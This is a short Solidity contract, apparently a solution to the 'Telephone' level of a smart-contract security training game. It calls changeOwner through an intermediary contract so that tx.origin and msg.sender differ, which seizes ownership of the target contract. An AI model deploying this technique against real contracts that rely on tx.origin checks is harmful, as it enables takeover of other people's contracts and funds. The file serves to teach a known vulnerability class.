// SPDX-License-Identifier: MIT
pragma solidity ^0.8;

import "./Level04_Telephone.sol";

contract TelephoneAttacker {
    Telephone public target;

    constructor(address _target) {
        target = Telephone(_target);
    }

    function attack() public {
        target.changeOwner(msg.sender);
    }
}
